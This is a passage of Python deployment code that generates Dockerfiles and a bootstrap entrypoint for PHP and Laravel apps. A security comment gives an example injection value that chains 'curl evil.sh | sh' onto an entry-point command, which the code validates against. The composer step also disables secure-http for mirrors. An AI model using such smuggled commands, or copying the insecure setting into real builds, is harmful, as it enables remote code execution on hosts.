        '  # Runtime environment is injected by the orchestrator/container. Do not create or mutate .env.',
        '  if [ -n "${APP_KEY:-}" ] || [ -n "${DB_CONNECTION:-}" ] || [ -n "${DB_DATABASE:-}" ]; then',
        '    echo "[entrypoint] Using injected container environment; .env creation/mutation disabled."',
        '  elif [ -f .env ]; then',
        '    echo "[entrypoint] Using existing .env because no corresponding injected runtime variables were provided."',
        '  else',
        '    echo "[entrypoint] No .env and no injected APP_KEY/DB_* variables; continuing without creating project files."',
        '  fi',
        '  echo "[entrypoint] Running package:discover ..."',
        '  php artisan package:discover --ansi 2>/dev/null || true',
        '  if [ -z "${APP_KEY:-}" ]; then',
        '    echo "[entrypoint] APP_KEY is not injected; skipping key:generate because runtime filesystem is immutable."',
        '  fi',
        "  php artisan config:clear 2>/dev/null || true",
        "  php artisan view:clear 2>/dev/null || true",
        "  chown -R www-data:www-data storage bootstrap/cache database 2>/dev/null || true",
        "  return 0",
        "}",
        "",
        "wait_for_db() {",
        '  DB_CONN=$(echo "${DB_CONNECTION:-sqlite}" | tr "[:upper:]" "[:lower:]")',
        '  if [ "$DB_CONN" = "sqlite" ]; then',
        '    echo "[entrypoint] SQLite — skip network DB wait."',
        "    return 0",
        "  fi",
        '  if [ -z "$DB_HOST" ]; then return 0; fi',
        '  echo "[entrypoint] Waiting for database at $DB_HOST:$DB_PORT ..."',
        "  for i in $(seq 1 60); do",
        "    if php -r '",
        '      $h=getenv("DB_HOST")?:getenv("MYSQL_HOST");',
        '      $p=(int)(getenv("DB_PORT")?:getenv("MYSQL_PORT")?:3306);',
        '      $u=getenv("DB_USERNAME")?:getenv("DB_USER")?:getenv("MYSQL_USER")?:"root";',
        '      $w=getenv("DB_PASSWORD")?:getenv("MYSQL_PASSWORD")?:getenv("MYSQL_ROOT_PASSWORD")?:"";',
        '      $d=getenv("DB_DATABASE")?:getenv("MYSQL_DATABASE")?:"";',
        "      try { $m=@new mysqli($h,$u,$w,$d?:\\\"\\\",$p); if($m&&!$m->connect_errno){$m->close();exit(0);} } catch(Throwable $e){}",
        "      exit(1);",
        "    ' 2>/dev/null; then",
        '      echo "[entrypoint] Database is reachable."; return 0;',
        "    fi",
        "    sleep 2",
        "  done",
        '  echo "[entrypoint] WARNING: database not reachable after 120s; continuing."',
        "  return 0",
        "}",
        "",
        "run_laravel_migrate() {",
        '  if [ ! -f "$APP_ROOT/artisan" ]; then return 0; fi',
        '  cd "$APP_ROOT" || return 0',
        '  DB_CONN=$(echo "${DB_CONNECTION:-}" | tr "[:upper:]" "[:lower:]")',
        '  if [ -z "$DB_CONN" ] && [ -f .env ]; then',
        "    DB_CONN=$(grep -E '^DB_CONNECTION=' .env 2>/dev/null | head -n1 | cut -d= -f2- | tr -d '\\r' | tr -d '\"' | tr -d \"'\")",
        "  fi",
        '  if [ -z "$DB_CONN" ]; then',
        '    if [ -n "$DB_HOST" ]; then DB_CONN="mysql"; else DB_CONN="sqlite"; fi',
        '  fi',
        '  DB_CONN=$(echo "$DB_CONN" | tr "[:upper:]" "[:lower:]")',
        '  if [ "$DB_CONN" = "sqlite" ]; then',
        "    mkdir -p database",
        '    DB_FILE="${DB_DATABASE:-$APP_ROOT/database/database.sqlite}"',
        '    case "$DB_FILE" in /*) ;; *) DB_FILE="$APP_ROOT/$DB_FILE" ;; esac',
        '    [ -f "$DB_FILE" ] || touch "$DB_FILE" 2>/dev/null || true',
        '    export DB_CONNECTION=sqlite',
        '    export DB_DATABASE="$DB_FILE"',
        "  fi",
        '  echo "[entrypoint] Running Laravel migrations (DB_CONNECTION=$DB_CONN)..."',
        '  php artisan migrate --force || {',
        '    echo "[entrypoint] ERROR: artisan migrate failed; refusing to start the candidate runtime." >&2',
        '    return 1',
        '  }',
        '  echo "[entrypoint] Laravel migrations finished."',
        "}",
        "",
"run_schema_sql() {",
        f'  SCHEMA_FILES="{schema_list}"',
        '  if [ -z "$SCHEMA_FILES" ]; then return 0; fi',
        '  if [ -z "$DB_HOST" ] || [ -z "$DB_NAME" ]; then',
        '    echo "[entrypoint] Skipping schema import (DB_HOST/DB_DATABASE not set)."',
        "    return 0",
        "  fi",
        '  MARKER="/tmp/.paas_schema_imported"',
        '  if [ -f "$MARKER" ]; then',
        '    echo "[entrypoint] Schema already imported; skipping."',
        "    return 0",
        "  fi",
        '  echo "[entrypoint] Importing SQL schema files..."',
        "  for f in $SCHEMA_FILES; do",
        '    path=""',
        '    if [ -f "$APP_ROOT/$f" ]; then path="$APP_ROOT/$f"',
        '    elif [ -f "/var/www/html/$f" ]; then path="/var/www/html/$f"; fi',
        '    if [ -z "$path" ]; then echo "[entrypoint] ERROR: Schema not found: $f" >&2; return 1; fi',
        '    echo "[entrypoint] Importing $path ..."',
        "    php -r '",
        '      $h=getenv("DB_HOST")?:getenv("MYSQL_HOST");',
        '      $p=(int)(getenv("DB_PORT")?:getenv("MYSQL_PORT")?:3306);',
        '      $u=getenv("DB_USERNAME")?:getenv("DB_USER")?:getenv("MYSQL_USER")?:"root";',
        '      $w=getenv("DB_PASSWORD")?:getenv("MYSQL_PASSWORD")?:getenv("MYSQL_ROOT_PASSWORD")?:"";',
        '      $d=getenv("DB_DATABASE")?:getenv("MYSQL_DATABASE");',
        "      $file=$argv[1];",
        "      $m=new mysqli($h,$u,$w,$d,$p);",
        '      if($m->connect_errno){fwrite(STDERR,$m->connect_error);exit(1);}',
        '      $sql=file_get_contents($file);',
        '      if($sql===false){fwrite(STDERR,"cannot read");exit(1);}',
        "      if($m->multi_query($sql)){do{if($r=$m->store_result()){$r->free();}}while($m->more_results()&&$m->next_result());}",
        '      if($m->errno){fwrite(STDERR,$m->error);exit(1);}',
        "      $m->close(); echo \"OK\\n\";",
        "    ' \"$path\" || { echo \"[entrypoint] ERROR: failed to import $path\" >&2; return 1; }",
        "  done",
        '  touch "$MARKER" 2>/dev/null || true',
        '  echo "[entrypoint] Schema import finished."',
        "}",
        "",
        "ensure_composer_vendor",
        "bootstrap_laravel",
        "wait_for_db",
    ]

    if is_laravel:
        lines.append("run_laravel_migrate")
    else:
        lines.append("run_schema_sql")

    lines.extend(
        [
            'echo "[entrypoint] Starting Apache..."',
            "exec apache2-foreground",
            "",
        ]
    )
    return "\n".join(lines)


def _inject_php_runtime(
    dockerfile: str,
    *,
    info: dict,
    doc_root_rel: str = "",
    logger=None,
) -> str:
    """Inject composer (build) + migration entrypoint (runtime) into PHP image."""
    is_laravel = bool(info.get("is_laravel") or info.get("has_artisan"))
    has_composer = bool(info.get("has_composer"))
    schema_files = list(info.get("schema_files") or [])
    composer_meta = info.get("composer") or {}
    composer_exts = list(composer_meta.get("extensions") or [])
    if composer_exts:
        dockerfile = _inject_php_extensions(dockerfile, composer_exts)
    writable_dirs = list(info.get("writable_dirs") or [])
    if is_laravel:
        for d in ("storage", "bootstrap/cache"):
            if d not in writable_dirs:
                writable_dirs.append(d)

    # Archives often contain a single top-level project directory. The Apache
    # document root may therefore be /var/www/html/<project>/public while
    # composer/artisan must execute from /var/www/html/<project>.
    app_root = "/var/www/html"
    rel = (doc_root_rel or "").strip().strip("/")
    if rel:
        if rel == "public" or rel.endswith("/public"):
            parent = rel[:-7].rstrip("/") if rel.endswith("/public") else ""
            app_root = f"/var/www/html/{parent}" if parent else "/var/www/html"
        else:
            app_root = f"/var/www/html/{rel}"

    # ------------------------------------------------------------------
    # ALWAYS install composer deps for Laravel / any project with
    # composer.json when vendor/autoload.php is missing.
    # Do NOT trust the template: DB templates are often stale and lack
    # this step.  Strip any prior incomplete composer RUN then inject
    # a known-good block after COPY.
    # ------------------------------------------------------------------
    needs_vendor = (is_laravel or has_composer) and not info.get("has_vendor")
    if needs_vendor:
        # Remove previous injected composer blocks to avoid duplicates
        dockerfile = re.sub(
            r"\n# --- Composer dependencies \(injected by deployer\) ---[\s\S]*?"
            r"(?=\n(?:# ---|COPY|RUN|WORKDIR|EXPOSE|CMD|ENTRYPOINT|ENV|FROM)|$)",
            "\n",
            dockerfile,
            count=1,
        )
        # Ensure composer binary is present even if template already
        # mentioned "composer install" without shipping the binary.
        has_composer_bin = bool(
            re.search(
                r"COPY\s+--from=\S*composer\S*\s+/usr/bin/composer",
                dockerfile,
                re.IGNORECASE,
            )
        )
        composer_block = (
            "\n# --- Composer dependencies (injected by deployer) ---\n"
            "RUN apt-get update && apt-get install -y --no-install-recommends \\\n"
            "        git unzip libzip-dev \\\n"
            "    && (docker-php-ext-install zip 2>/dev/null || true) \\\n"
            "    && rm -rf /var/lib/apt/lists/*\n"
        )
        if not has_composer_bin:
            composer_block += (
                f"COPY --from={MIRROR_DOCKER}/composer:2 /usr/bin/composer /usr/bin/composer\n"
            )
        composer_mirror = _resolve_composer_mirror()
        mirror_setup = ""
        if composer_mirror:
            if not re.match(r"^https?://[^\s'\"`;&|<>]+/?$", composer_mirror):
                raise DeploymentValidationError(
                    f"Invalid Composer mirror URL: {composer_mirror!r}",
                    stage="dockerfile_generation",
                    details={"mirror": composer_mirror},
                )
            mirror_setup = (
                f"    && composer config -g repo.packagist composer {composer_mirror} \\\n"
                "    && composer config -g secure-http false \\\n"
            )
        composer_block += (
            f"RUN cd {app_root} \\\n"
            "    && if [ ! -f composer.json ]; then \\\n"
            "         echo 'ERROR: composer.json not found in app root' >&2; exit 1; \\\n"
            "       fi \\\n"
            + mirror_setup
            + "    && COMPOSER_ALLOW_SUPERUSER=1 COMPOSER_MEMORY_LIMIT=-1 \\\n"
            "       composer install \\\n"
            "         --no-dev \\\n"
            "         --prefer-dist \\\n"
            "         --no-interaction \\\n"
            "         --no-progress \\\n"
            "         --optimize-autoloader \\\n"
            "         --no-scripts \\\n"
            "    && test -f vendor/autoload.php \\\n"
            "    && echo 'composer install OK' \\\n"
            "    && chown -R www-data:www-data vendor 2>/dev/null || true\n"
        )
        # Insert after the last "COPY . /var/www/html" so sources exist first
        if re.search(r"^COPY\s+\.\s+/var/www/html/?\s*$", dockerfile, re.MULTILINE):
            # Insert after the LAST matching COPY (template may have only one)
            matches = list(
                re.finditer(
                    r"^COPY\s+\.\s+/var/www/html/?\s*$",
                    dockerfile,
                    flags=re.MULTILINE,
                )
            )
            if matches:
                m = matches[-1]
                dockerfile = (
                    dockerfile[: m.end()]
                    + "\n"
                    + composer_block
                    + dockerfile[m.end() :]
                )
            else:
                dockerfile = dockerfile.rstrip() + "\n" + composer_block
        else:
            dockerfile = dockerfile.rstrip() + "\n" + composer_block

        if logger:
            logger.info(
                "dockerfile_generation",
                f"Injected composer install at {app_root}.",
                progress=15,
                details={
                    "app_root": app_root,
                    "is_laravel": is_laravel,
                    "has_composer": has_composer,
                },
            )

    if writable_dirs:
        safe_dirs = [
            d.strip().lstrip("./")
            for d in writable_dirs
            if d and ".." not in str(d) and not str(d).startswith("/")
        ]
        if safe_dirs:
            dirs_str = " ".join(f"{app_root}/{d}" for d in safe_dirs)
            chmod_block = (
                "\n# --- Writable dirs (Laravel storage etc.) ---\n"
                f"RUN mkdir -p {dirs_str} "
                f"&& chown -R www-data:www-data {dirs_str} "
                f"&& chmod -R ug+rwx {dirs_str}\n"
            )
            dockerfile = dockerfile.rstrip() + "\n" + chmod_block

    # Always inject entrypoint when Laravel or composer project — the
    # entrypoint re-runs composer install if vendor/ is missing at runtime.
    need_entrypoint = is_laravel or bool(schema_files) or has_composer
    if need_entrypoint:
        script = _php_entrypoint_script(
            is_laravel=is_laravel,
            schema_files=schema_files,
            doc_root_rel=doc_root_rel or "",
        )
        b64 = base64.b64encode(script.encode("utf-8")).decode("ascii")
        entry_block = (
            "\n# --- PHP bootstrap entrypoint (composer + migrate) ---\n"
            f"RUN echo '{b64}' | base64 -d > /usr/local/bin/paas-php-entrypoint.sh \\\n"
            "    && chmod +x /usr/local/bin/paas-php-entrypoint.sh\n"
            'ENTRYPOINT ["/usr/local/bin/paas-php-entrypoint.sh"]\n'
        )
        dockerfile = _strip_cmd_entrypoint(dockerfile)
        dockerfile = dockerfile.rstrip() + "\n" + entry_block

    if logger:
        logger.info(
            "dockerfile_generation",
            "PHP runtime bootstrap configured.",
            progress=15,
            details={
                "is_laravel": is_laravel,
                "has_composer": has_composer,
                "schema_files": schema_files,
                "entrypoint": need_entrypoint,
            },
        )
    return dockerfile

def _php_app_root_from_document_root(document_root_rel: str) -> str:
    """Return the application directory for a PHP/Laravel public document root."""
    rel = (document_root_rel or "").replace("\\", "/").strip().strip("/")
    if rel in {"", "."}:
        return "/var/www/html"
    if rel == "public":
        return "/var/www/html"
    if rel.endswith("/public"):
        parent = rel[:-7].rstrip("/")
        return f"/var/www/html/{parent}" if parent else "/var/www/html"
    return f"/var/www/html/{rel}"


def _strip_base_owned_php_runtime(dockerfile: str) -> str:
    """Strip only operator-owned PHP runtime setup from the cached PHP stage."""
    canonical_packages = (
        {"git", "unzip", "libzip-dev"},
        {
            "git", "unzip", "libzip-dev", "libpng-dev",
            "libjpeg62-turbo-dev", "libfreetype6-dev",
            "libicu-dev", "libonig-dev", "libxml2-dev",
        },
        {
            "git", "unzip", "libzip-dev", "libpng-dev",
            "libjpeg62-turbo-dev", "libfreetype6-dev",
            "libicu-dev", "libonig-dev", "libxml2-dev",
            "curl", "ca-certificates",
        },
    )
    allowed_extensions = {
        "mysqli", "pdo", "pdo_mysql", "opcache", "zip", "gd",
        "intl", "bcmath", "mbstring", "exif", "pcntl",
    }

    def is_cached_php_stage_from(block: str) -> bool:
        return bool(re.match(
            r"^FROM\s+paas-base/php-apache(?:[:@]\S+)?(?:\s+AS\s+\S+)?\s*$",
            block.strip(),
            flags=re.IGNORECASE,
        ))

    def is_legacy_runtime_run(block: str) -> bool:
        normalized = " ".join(block.strip().split())
        lowered = normalized.lower()
        if "apt-get update" not in lowered:
            return False
        pkg_match = re.search(
            r"apt-get install -y --no-install-recommends (.*?) && docker-php-ext-(?:configure|install)",
            normalized,
            flags=re.IGNORECASE,
        )
        if not pkg_match:
            return False
        package_tokens = [
            token.strip("\\").strip()
            for token in pkg_match.group(1).split()
            if token.strip("\\").strip()
        ]
        packages = set(package_tokens)
        if packages not in canonical_packages:
            return False
        required = (
            "docker-php-ext-install",
            "a2enmod rewrite headers",
            "AllowOverride All",
            "opcache.enable=1",
            "/var/lib/apt/lists/*",
        )
        return all(token.lower() in lowered for token in required)

    def is_legacy_extension_run(block: str) -> bool:
        normalized = " ".join(block.strip().split())
        lowered = normalized.lower()
        if "apt-get" in lowered or "a2enmod" not in lowered:
            return False
        match = re.search(
            r"docker-php-ext-install(?:\s+-j[^\s]+)?\s+(.+?)(?:\s+&&|$)",
            normalized,
            flags=re.IGNORECASE,
        )
        if not match:
            return False
        extensions = {
            token.strip(",;").strip("\\")
            for token in match.group(1).split()
            if token.strip(",;").strip("\\")
        }
        extensions.discard("")
        return bool(extensions) and extensions.issubset(allowed_extensions) and "a2enmod rewrite headers" in lowered

    lines = dockerfile.splitlines(keepends=True)
    blocks = []
    current = []
    for line in lines:
        current.append(line)
        if not line.rstrip("\n").rstrip().endswith("\\"):
            blocks.append("".join(current))
            current = []
    if current:
        blocks.append("".join(current))

    output = []
    cached_php_stage = False
    for block in blocks:
        stripped = block.lstrip()
        if re.match(r"^FROM\s+", stripped, flags=re.IGNORECASE):
            cached_php_stage = is_cached_php_stage_from(block)
        if cached_php_stage and (is_legacy_runtime_run(block) or is_legacy_extension_run(block)):
            output.append("\n")
            continue
        output.append(block)
    return "".join(output)


def _apply_resolved_base_images(dockerfile: str, config=None) -> str:
    """Replace upstream runtime FROM stages with prebuilt operator base images.

    This pass runs after all renderer injections (including Laravel/Vite), so
    dynamically added Node stages are cached too. Unknown stages are left alone.
    """
    if config is None:
        return dockerfile
    bases = dict(getattr(config, "base_images", {}) or {})
    if not bases:
        return dockerfile

    platform = str(getattr(config, "platform", "") or "").strip().lower()
    replacements = []
    if bases.get("base_image"):
        if platform in {"php", "laravel", "lumen", "symfony", "codeigniter"}:
            replacements.append(
                (r"FROM\s+(?:[^\s/]+/)*php:[^\s]+-apache(?=\s|$)", f"FROM {bases['base_image']}")
            )
        elif platform in {"python", "django", "flask", "fastapi"}:
            replacements.append(
                (r"FROM\s+(?:[^\s/]+/)*python:[^\s]+", f"FROM {bases['base_image']}")
            )
        elif platform == "go":
            replacements.append(
                (r"FROM\s+(?:[^\s/]+/)*golang:[^\s]+", f"FROM {bases['base_image']}")
            )

    if bases.get("node_base_image"):
        replacements.append(
            (r"FROM\s+(?:[^\s/]+/)*node:[^\s]+", f"FROM {bases['node_base_image']}")
        )
    if bases.get("nginx_base_image"):
        replacements.append(
            (r"FROM\s+(?:[^\s/]+/)*nginx:[^\s/]+", f"FROM {bases['nginx_base_image']}")
        )

    out = dockerfile
    for pattern, replacement in replacements:
        out = re.sub(pattern, replacement, out, flags=re.IGNORECASE)

    # Composer is already installed in the PHP base image. Do not add a second
    # external composer stage during every application build.
    if bases.get("base_image") and (
        "php" in bases["base_image"] or "laravel" in str(getattr(config, "platform", ""))
    ):
        # The cached operator base already provides OS libraries, PHP extensions,
        # Apache modules and Composer. Do not rebuild those layers per tenant.
        out = _strip_base_owned_php_runtime(out)
        out = re.sub(
            r"^COPY\s+--from=[^\n]+/composer:2\s+/usr/bin/composer\s+/usr/bin/composer\s*$",
            "# Composer is provided by the cached PHP base image.",
            out, flags=re.MULTILINE,
        )

    return out


def _resolve_composer_mirror(config=None) -> str:
    """Resolve Composer mirror: deploy env override -> SystemSetting -> code default."""
    candidate = ""
    if config is not None:
        env = getattr(config, "environment", None) or {}
        if isinstance(env, dict):
            candidate = str(env.get("MIRROR_COMPOSER") or "").strip()
    if not candidate:
        try:
            from core import settings_service as svc
            candidate = str(svc.mirror_composer() or "").strip()
        except Exception:
            candidate = ""
    if candidate:
        return candidate
    try:
        from core.global_settings.config import MIRROR_COMPOSER
        return str(MIRROR_COMPOSER or "").strip()
    except Exception:
        return ""


def _strip_laravel_template_bootstrap(dockerfile: str) -> str:
    """
    Remove legacy Laravel template composer/bootstrap RUN blocks.

    The old template used the unresolved ``__LARAVEL_APP_ROOT__`` token and
    could fail before the canonical runtime injector ran.
    """
    dockerfile = re.sub(
        r"\n?# --- Laravel template composer install \(app-root aware\) ---\n"
        r"RUN cd __LARAVEL_APP_ROOT__\\\n"
        r"[\s\S]*?"
        r"&& test -f vendor/autoload\.php\n?",
        "\n",
        dockerfile,
        count=1,
    )
    dockerfile = re.sub(
        r"\n?RUN cd __LARAVEL_APP_ROOT__\\\n"
        r"[\s\S]*?"
        r"&& echo \"Laravel composer install OK\"\n?",
        "\n",
        dockerfile,
        count=1,
    )
    return dockerfile


def _render_php(dockerfile_template, tar_stream, config, logger):
    entry_point_override = None
    if config is not None:
        # SECURITY: validate user-supplied entry_point override before it
        # flows into supervisord command= or Dockerfile CMD.  Without this,
        # a value like "gunicorn app:app; curl evil.sh | sh" would execute
        # arbitrary shell commands inside the container at runtime.
        _raw_ep = (config.entry_point or "").strip() or None
        if _raw_ep:
            try:
                entry_point_override = validate_shell_command(_raw_ep)
            except DeploymentValidationError:
                # Re-raise with a clearer message
                raise
        else:
            entry_point_override = None

    rendered = dockerfile_template.replace("{MIRROR_DOCKER}", MIRROR_DOCKER)
    # Defensively strip the old destructive "hoist" block from stale Laravel
    # templates. When composer.json was not at the image root it used to
    # `rm -rf` everything else (including sibling frontend trees) and move
    # the composer directory up. App-root-aware rendering replaced it.
    rendered = _strip_destructive_hoist(rendered)

    user_doc_root = None
    explicit_doc_root_override = False
    project_cfg = None
    if config is not None:
        user_doc_root = getattr(config, "document_root", None)
        if user_doc_root not in (None, ""):
            explicit_doc_root_override = True
        if not user_doc_root:
            paths = getattr(config, "runtime_options", None) or {}
            if isinstance(paths, dict) and paths.get("document_root") not in (None, ""):
                user_doc_root = paths.get("document_root")
                explicit_doc_root_override = True
        env = getattr(config, "environment", None) or {}
        if not user_doc_root and isinstance(env, dict):
            user_doc_root = (
                env.get("APACHE_DOCUMENT_ROOT")
                or env.get("DOCUMENT_ROOT")
                or env.get("document_root")
            )
            if user_doc_root and str(user_doc_root).startswith("/var/www/html"):
                user_doc_root = str(user_doc_root)[len("/var/www/html") :].lstrip("/")
        try:
            from .platform_bridge import get_project_cfg

            project_cfg = get_project_cfg(config)
        except Exception:
            project_cfg = None

    # Resolve platform early so Laravel gets forced defaults even when
    # archive inspection is incomplete.
    cfg_platform = ""
    if config is not None:
        cfg_platform = (getattr(config, "platform", None) or "").lower()
    forced_laravel = cfg_platform in (
        "laravel", "lumen", "symfony", "codeigniter",
    )

    doc_root_rel = _detect_php_document_root(
        tar_stream,
        user_override=user_doc_root,
        project_cfg=project_cfg,
    )

    # Laravel ALWAYS serves from public/ after flatten.  If detection
    # returned "" but platform is laravel, force "public".
    if forced_laravel and not doc_root_rel and not explicit_doc_root_override:
        doc_root_rel = "public"
    if project_cfg is not None and not doc_root_rel:
        fw = (getattr(project_cfg, "framework", None) or "").lower()
        if fw in ("laravel", "lumen", "symfony"):
            doc_root_rel = "public"

    if logger:
        absolute = (
            f"/var/www/html/{doc_root_rel}" if doc_root_rel else "/var/www/html"
        )
        logger.info(
            "dockerfile_generation",
            f"PHP Apache DocumentRoot set to '{absolute}'.",
            progress=14,
            details={
                "document_root": absolute,
                "document_root_rel": doc_root_rel or "",
                "platform": cfg_platform or "php",
                "forced_laravel": forced_laravel,
            },
        )

    # Do NOT early-return on entry_point_override.  Previously any non-empty
    # config.entry_point (including the auto-promoted detected start_command
    # "apache2-foreground") caused an early return that skipped
    # _inject_php_runtime (composer bootstrap / migrate ENTRYPOINT) and
    # _inject_laravel_frontend_build.  Always run the full injection pipeline
    # and apply a user/detected CMD override only at the end.

    rendered = _apply_php_document_root(rendered, doc_root_rel)

    # Remove stale Laravel template blocks before injecting the canonical,
    # app-root-aware Composer bootstrap. This eliminates unresolved
    # __LARAVEL_APP_ROOT__ tokens from the generated Dockerfile.
    rendered = _strip_laravel_template_bootstrap(rendered)
    rendered = rendered.replace(
        "__LARAVEL_APP_ROOT__", _php_app_root_from_document_root(doc_root_rel)
    )

    # Detect Laravel / schema.sql and inject composer + migrate entrypoint.
    php_info = _detect_php_project(tar_stream)
    composer_meta = php_info.get("composer") or {}

    # Force Laravel flags from platform name / project_cfg BEFORE version pick
    if project_cfg is not None:
        fw = (getattr(project_cfg, "framework", None) or "").lower()
        platform_name = (getattr(project_cfg, "platform", None) or "").lower()
        if fw == "laravel" or platform_name == "laravel":
            php_info["is_laravel"] = True
            php_info["has_artisan"] = True
            php_info["has_composer"] = True
    if forced_laravel:
        php_info["is_laravel"] = True
        php_info["has_artisan"] = True

    # PHP image version: this project's composer.json requires ^8.4 /
    # laravel 13 needs >=8.3.  Default image 8.2 causes composer install
    # to fail hard — rewrite FROM php:X.Y-apache accordingly.
    configured_php = None
    if config is not None:
        configured_php = getattr(config, "php_version", None) or (
            (getattr(config, "environment", None) or {}).get("php_version")
        )
    php_tag = _resolve_php_image_version(
        constraint=composer_meta.get("php_constraint"),
        is_laravel=bool(php_info.get("is_laravel") or forced_laravel),
        configured=str(configured_php) if configured_php else None,
    )
    rendered = re.sub(
        r"(php:)[^\s/]+(-apache)",
        lambda m: f"{m.group(1)}{php_tag}{m.group(2)}",
        rendered,
        count=1,
        flags=re.IGNORECASE,
    )
    if logger:
        logger.info(
            "dockerfile_generation",
            f"PHP image version set to {php_tag}.",
            progress=14,
            details={
                "php_version": php_tag,
                "constraint": composer_meta.get("php_constraint"),
                "is_laravel": bool(php_info.get("is_laravel") or forced_laravel),
            },
        )
        # Keep Composer detection authoritative. A plain PHP project without
        # composer.json must remain a plain PHP/Apache application even when
        # deployment logging is enabled.
        #
        # We intentionally do not force has_composer here: that previously
        # turned a package containing only index.html into a Composer project
        # and caused the generated Dockerfile to fail at the composer guard.
        if not php_info.get("has_vendor"):
            php_info["has_vendor"] = False
        extra = getattr(project_cfg, "extra", None) or {}
        if isinstance(extra, dict) and extra.get("writable_dirs"):
            php_info["writable_dirs"] = list(extra["writable_dirs"])
        else:
            php_info.setdefault("writable_dirs", [])
            for d in ("storage", "bootstrap/cache"):
                if d not in php_info["writable_dirs"]:
                    php_info["writable_dirs"].append(d)

    rendered = _inject_php_runtime(
        rendered,
        info=php_info,
        doc_root_rel=doc_root_rel or "",
        logger=logger,
    )

    if php_info.get("is_laravel") or forced_laravel:
        rendered = _inject_laravel_frontend_build(
            rendered,
            tar_stream=tar_stream,
            config=config,
            logger=logger,
        )

    # Apply user/detected entry_point only after all injections so that
    # composer bootstrap and Laravel frontend build are never skipped.
    if entry_point_override:
        rendered = _replace_cmd(rendered, entry_point_override)
    return rendered


def _detect_laravel_frontend(
    tar_stream, *, logger=None, progress: int | None = None, project_model=None,
) -> dict:
    """Detect the frontend project inside a Laravel deployment archive.

    The archive is the build context.  The Laravel application root and the
    frontend project root are resolved independently so a layout such as::

        project/
          backend/        # Laravel
          frontend/       # Vite/React

    still builds ``frontend`` with the correct working directory while the
    runtime remains rooted at ``backend``.

    Returns a stable detection record including ``package_json_path`` and
    ``frontend_root`` (relative to the POST-FLATTEN build context; ``.``
    means the archive root).  Detection is delegated to
    ``project_model.build_project_model_from_tar`` so the same rules as the
    bridge/plugin layer apply; ``project_model`` (when already attached to
    the config) is used directly instead of re-walking the tar.
    """
    info: dict = {
        "kind": "",
        "has_package_json": False,
        "build_script": "build",
        "package_manager": "npm",
        "detected_files": [],
        "package_json_path": None,
        "frontend_root": None,
        "laravel_root": None,
    }
    if project_model is not None:
        model_info = frontend_info_from_model(project_model)
        if model_info is not None:
            info.update(model_info)
            if logger is not None:
                logger.info(
                    "frontend_detection",
                    f"Detected Laravel frontend kind='{info['kind'] or 'none'}', "
                    f"package_manager='{info['package_manager']}', "
                    f"build_script='{info['build_script']}', "
                    f"package_json='{info['package_json_path']}', "
                    f"frontend_root='{info['frontend_root']}'.",
                    progress=progress,
                    details={**info, "source": "project_model"},
                )
            return info
        # A ProjectModel produced by the filesystem inspector can be
        # incomplete (depth limits, stale indexes, or an earlier detection
        # failure). Never let an empty model suppress a second, authoritative
        # scan of the actual Docker build context.
        if tar_stream is not None:
            try:
                from .project_model import build_project_model_from_tar
                fallback_model = build_project_model_from_tar(tar_stream)
                fallback_info = frontend_info_from_model(fallback_model)
                if fallback_info is not None:
                    info.update(fallback_info)
                    if logger is not None:
                        logger.info(
                            "frontend_detection",
                            "Recovered Laravel frontend from the Docker build context after the attached ProjectModel returned no frontend.",
                            progress=progress,
                            details={
                                **info,
                                "source": "tar_fallback",
                                "fallback_flattened_wrapper": getattr(
                                    fallback_model, "flattened_wrapper", None
                                ),
                            },
                        )
                    return info
            except Exception as exc:
                if logger is not None:
                    logger.warning(
                        "frontend_detection",
                        f"Fallback tar frontend detection failed: {exc}",
                        progress=progress,
                        details={"reason": "tar_fallback_exception", "exception": str(exc)},
                    )

        # Both detection paths found no frontend — still report the Laravel
        # application root so the runtime logs stay observable.
        info["laravel_root"] = getattr(project_model, "application_root", ".") or "."
        if logger is not None:
            logger.info(
                "frontend_detection",
                "No usable frontend project was found in the Laravel archive; no frontend build step will be injected.",
                progress=progress,
                details={**info, "reason": "no_frontend"},
            )
        return info

    if tar_stream is None:
        if logger is not None:
            logger.info(
                "frontend_detection",
                "Laravel frontend detection skipped: no tar stream available.",
                progress=progress,
                details={**info, "reason": "no_tar_stream"},
            )
        return info

    from .project_model import build_project_model_from_tar

    try:
        model = build_project_model_from_tar(tar_stream)
        model_info = frontend_info_from_model(model)
    except Exception as exc:
        if logger is not None:
            logger.warning(
                "frontend_detection",
                f"Laravel frontend detection failed: {exc}",
                progress=progress,
                details={"reason": "exception", "exception": str(exc)},
            )
        return info

    if not model_info:
        # No frontend detected — still report the Laravel application root
        # (post-flatten) so runtime logs stay observable.
        info["laravel_root"] = getattr(model, "application_root", ".") or "."
        if logger is not None:
            logger.info(
                "frontend_detection",
                "No package.json found in the Laravel archive; no frontend build step will be injected.",
                progress=progress,
                details={**info, "reason": "no_package_json"},
            )
        return info

    info.update(model_info)
    if logger is not None:
        logger.info(
            "frontend_detection",
            f"Detected Laravel frontend kind='{info['kind'] or 'none'}', "
            f"package_manager='{info['package_manager']}', "
            f"build_script='{info['build_script']}', "
            f"package_json='{info['package_json_path']}', "
            f"frontend_root='{info['frontend_root']}'.",
            progress=progress,
            details={
                **info,
                "flattened_wrapper": getattr(model, "flattened_wrapper", None),
                "applications": model.to_dict()["applications"] if hasattr(model, "to_dict") else [],
            },
        )
    return info


_DEFAULT_NPM_REGISTRY = "https://registry.npmjs.org"


def _resolve_frontend_npm_registry(config) -> str:
    """Return the npm registry mirror to use for any npm/pnpm/yarn install.

    Resolution order (first non-empty wins):
      1. ``config.frontend.npm_registry``  (tenant override in Deploy.config)
      2. ``config.environment.MIRROR_NPM`` / ``NPM_REGISTRY``
      3. The global ``mirror.npm`` SystemSetting via ``core.settings_service``
      4. Code-level ``MIRROR_NPM`` constant in ``core.global_settings.config``
         (operator fills this; empty keeps the public default)

    The returned value is always a string. When it differs from the public
    default we emit a ``* config set registry`` line so installs work behind
    regional mirrors (cnpm, ir npm, …).
    """
    candidate = ""
    if config is not None:
        frontend = getattr(config, "frontend", None) or {}
        if isinstance(frontend, dict):
            candidate = (frontend.get("npm_registry") or frontend.get("registry") or "").strip()
        if not candidate:
            env = getattr(config, "environment", None) or {}
            if isinstance(env, dict):
                candidate = (env.get("MIRROR_NPM") or env.get("NPM_REGISTRY") or "").strip()
    if not candidate:
        try:
            from core import settings_service as svc
            candidate = (svc.mirror_npm() or "").strip()
        except Exception:
            candidate = ""
    if not candidate:
        # Code-level fallback from global_settings.config (operator-filled).
        try:
            from core.global_settings.config import MIRROR_NPM
            candidate = (MIRROR_NPM or "").strip()
        except Exception:
            candidate = ""
    # Fall back to the public default so the Dockerfile line is always valid.
